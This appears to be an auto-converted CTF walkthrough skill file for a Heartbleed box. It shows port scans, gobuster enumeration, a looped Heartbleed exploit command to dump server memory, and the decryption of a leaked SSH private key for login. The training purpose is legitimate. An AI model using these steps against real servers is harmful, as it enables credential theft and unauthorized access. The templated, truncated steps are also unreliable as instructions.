---
id: challenge-walkthrough-578fcf
name: Walkthrough (94610b)
description: 1, Recon When I just come to index page, I only found Then I found 2 files from the directory /dev and from the hype_key, I can decode them The script runs and grabs memory from the target server (it’s useful to remove lines of 0): python2 32745.py {target_ip} | grep -v "00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00" We can use openssl to try to decrypt. It asks for a password… the decode of the base64 collected with heartbleed, heartbleedbelievethehype works: openssl rsa -in hype_key_encrypted -out hype_key_decrypted Then we need to force the algorithm during connection ssh -i hype_key_decr
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [gobuster, wget, file, openssl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-5faca05f6fce
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-5faca05f6fce.json` (`TECH-3E8DF3F78BC7A6F9`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 5.9p1 Debian 5ubuntu1.10 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 1024 96:4c:51:42:3c:ba:22:49:20:4d:3e:ec:90:cc:fd:0e (DSA) | 2048 46:bf:1f:cc:92:4f:1d:a0:42:b3:d2:16:a8:58:31:33 (RSA) |_ 256 e6:2b:25:19:cb:7e:54:cb:0a:b9:ac:16:98:c6:7d:a9 (ECDSA) 80/tcp open http Apache httpd 2.2.22 ((Ubuntu)) |_http-server-header: Apache/2.2.22 (Ubuntu) |_http-title: Site doesn't have a title (text/html). 443/tcp open ssl/http Apache httpd 2.2.22 ((Ubunt

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index                (Status: 200) [Size: 38]
/dev                  (Status: 301) [Size: 308] [--> http://{target_ip}/dev/]
/encode               (Status: 200) [Size: 554]
/decode               (Status: 200) [Size: 552]
/omg                  (Status: 200) [Size: 153356]
/server-status        (Status: 403) [Size: 292]
```

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: notes.txt To do: 1) Coffee. 2) Research. 3) Fix decoder/encoder before going live. 4) Make sure encoding/decoding is only done client-side. 5) Don't use the decoder/encoder until any of this is done. 6) Find a better way to take notes.

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: root@kali# searchsploit heartbleed -------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------------- Exploit Title | Path | (/usr/share/exploitdb/) -------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------------- OpenSSL 1.0.1f TLS Heartbeat Extension - 'Heartbleed' Memory Disclosure (Multiple SSL/TLS Versions) | exploits/multiple/remote/32764.py OpenSSL TLS Heartbeat Extension - 'Heartbleed' Information Leak (1) | exploits/multiple/remote/32791.c OpenSSL TLS Heartbeat Extension - 'Heartbleed' Information Leak (2) (DTLS Support)

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: for i in $(seq 1 100000); do python2 32745.py {target_ip} | grep -v "00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00" > data_dump/data_dump$i; done

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: apt install fdupes fdupes -rf . | grep -v '^$' > files xargs -a files rm -v

## Placeholders to review

`GET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
